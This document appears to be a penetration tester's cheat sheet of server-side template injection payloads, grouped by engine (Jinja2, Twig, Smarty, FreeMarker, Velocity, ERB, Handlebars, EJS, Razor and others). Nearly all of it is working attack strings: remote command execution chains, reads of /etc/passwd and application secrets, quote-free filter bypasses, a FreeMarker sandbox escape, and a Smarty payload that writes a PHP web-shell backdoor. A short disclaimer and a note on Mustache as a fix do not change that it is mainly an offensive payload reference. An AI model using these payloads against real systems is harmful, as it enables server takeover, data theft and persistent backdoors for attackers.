# Engine-specific exploitation payloads

Distilled from notes 01, 04, 06, 14, 19, 20, 21, 23. Paraphrased. Always prove with a benign `id`/`7*7` first; never run destructive or data-exfiltration commands outside an authorized engagement.

## Python

**Jinja2 (Flask)** - detect `{{7*'7'}}` -> `7777777`. Object-traversal RCE (note 19):
```
{{ ''.__class__.__mro__[1].__subclasses__() }}          # or [].__class__.__base__.__subclasses__()
# index to subprocess.Popen / os._wrap_close etc., then:
{{ ''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate() }}
```
Globals shortcuts: `{{ cycler.__init__.__globals__.os.popen('id').read() }}`, `{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}` (note 06), `{{ get_flashed_messages.__globals__ }}`, `{{ lipsum.__globals__.os.popen('id').read() }}`, `{{ request.application.__globals__ }}`. Info: `{{ config }}`, `{{ config.items() }}` (leaks SECRET_KEY etc.).

**Mako (Pyramid/Pylons)** - native code blocks:
```
<% import os %>${ os.popen('id').read() }
# no-import, no-quote: ${ self.module.cache.util.os.popen(str().join(chr(i)for(i)in[105,100])).read() }
```

**Tornado** - `{% import os %}{{ os.popen('id').read() }}`.

## PHP

**Twig** - detect `{{7*'7'}}` -> `49`. Unsandboxed filter-callback RCE (note 01):
```
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}              # modern callback-accepting filters
{{['id',1]|sort('system')|join}}         # sort filter-as-function (CVE-2022-23614 class)
```
Sandboxed: `{{_self.displayBlock(...)}}` gadget; `_context` enumeration (see sandbox ref).

**Smarty** - single-brace `{...}`. Detect `{$smarty.version}`. Unsandboxed: `` {php}echo `id`;{/php} `` (note 21). Sandboxed file read: `{self::getStreamVariable("file:///etc/passwd")}`; file write backdoor `{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']);?>",self::clearConfig())}`.

**Blade (Laravel)** - `{{...}}` runs PHP: `{{ system('id') }}`; `@php echo system('id'); @endphp`; no-quote `{{passthru(implode(null,array_map(chr(99).chr(104).chr(114),[105,100])))}}`.

## Java

**FreeMarker** (Spring, Struts) - `${7*7}`. RCE via the `Execute` TemplateModel (note 01):
```
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
${"freemarker.template.utility.Execute"?new()("id")}
# ObjectConstructor / JythonRuntime alternatives also exist.
```
Filter-bypass build (note 14): `${(6?lower_abc+...)?new()(9?lower_abc+4?lower_abc)}`.

*Hardened FreeMarker (modern `DefaultMemberAccessPolicy` / `TemplateClassResolver.SAFER_RESOLVER`)*: `?new()` is blocked for `Execute`/`ObjectConstructor`/`JythonRuntime`, AND `Class.newInstance`, `Constructor.newInstance`, `Method.invoke` are blacklisted (they render as null/missing). But the reflective LOOKUPS stay open: `getClass`, `getProtectionDomain` (`.protectionDomain`), `getClassLoader` (reach it as `...protectionDomain.classLoader` to dodge the `Class.getClassLoader` block), `loadClass`, `getMethod`, `getConstructor`. When instantiation/invoke are blocked, drop reflection and chain DIRECT method calls on live objects to a static file read (verified against the PortSwigger sandboxed-FreeMarker EXPERT lab):
```
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve("/home/carlos/my_password.txt").toURL().openStream().readAllBytes()?join(" ")}
```
This returns the file bytes as space-separated decimal code points (convert to ASCII). The gadget uses only getters already reachable on the in-scope `product` object - no `new()`, no `newInstance`, no `invoke`. General rule: **when `newInstance`/`invoke` are blacklisted, prefer a direct-method-call chain (object -> getter -> getter -> dangerous capability) over reflective instantiation.** Map the sandbox first by probing which primitives render vs error (null/missing = blocked member; "not allowed" = resolver block).

**Velocity** - `#set($x=7*7)$x`. RCE via ClassTool reflection (note 01):
```
$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")
# full output: #set($str=$class.inspect("java.lang.String").type) ... #foreach loop over getInputStream
```

**Groovy (Grails)** - `${"id".execute().text}`; no-quote `${x=new String();for(i in[105,100]){x+=((char)i).toString()};x.execute().text}`.

**Thymeleaf / Spring (SpEL-adjacent)** - `${T(java.lang.Runtime).getRuntime().exec('id')}`, `*{...}` selection; note these shade into Expression-Language injection.

## Ruby

**ERB** - `<%= 7*7 %>`. Direct: `<%= system("id") %>`, `` <%= `id` %> ``, `<%= IO.popen('id').read %>`; file read `<%= File.open('/etc/passwd').read %>`, dir list `<%= Dir.entries('/') %>` (note 04). Breakout: `%><%=`id``.

**Slim / Haml** - Ruby interpolation `#{...}`: `#{`id`}`.

## Node.js / JavaScript

**Handlebars** - no arithmetic; detect `{{this.__proto__.constructor.name}}`. RCE (note 20): `process.mainModule.constructor._load('child_process').exec('id')` (via helper/prototype abuse; classic Handlebars `#with`/`lookup` gadget registers a helper that returns the require chain).

**Pug / Jade** - `= 7*7`; RCE `- var x = root.process.mainModule.require('child_process'); = x.exec('id')` (note 01).

**EJS** - `<%= 7*7 %>`; `<%- global.process.mainModule.require('child_process').execSync('id') %>`; also the `settings[...]`/`opts` RCE for `reply.view` misuse.

**lodash `_.template`** - `${...}` ES delimiter eval (note 23, CVE-2021-23337): `${JSON.stringify(process.env)}`, `${7*7}` -> 49; HTML-escaping does NOT stop it.

**Nunjucks** - `{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}`.

## .NET

**Razor** - `@(7*7)`; pure C#: `@System.Diagnostics.Process.Start("cmd.exe","/c id")`; no-quote build from `int[]` then `@System.Diagnostics.Process.Start(_PROGRAM_,_COMMAND_)` (note 06).

## Go

**text/template** vs **html/template** - detect `{{print "x"}}` / `{{. }}`; Go templates are logic-light. `{{.}}` dumps the passed data model (info disclosure); method calls on exposed structs are the main lever; RCE usually needs an exposed method that runs commands. `html/template` auto-escapes output (mitigates XSS, not data leak).

## Logic-less (expected safe)
**Mustache** - no control flow, no function calls; the recommended fix target (Shopify switched Handlebars -> Mustache, note 20). If you only get `{{var}}` substitution with no evaluation, it is likely Mustache or a logic-less config.
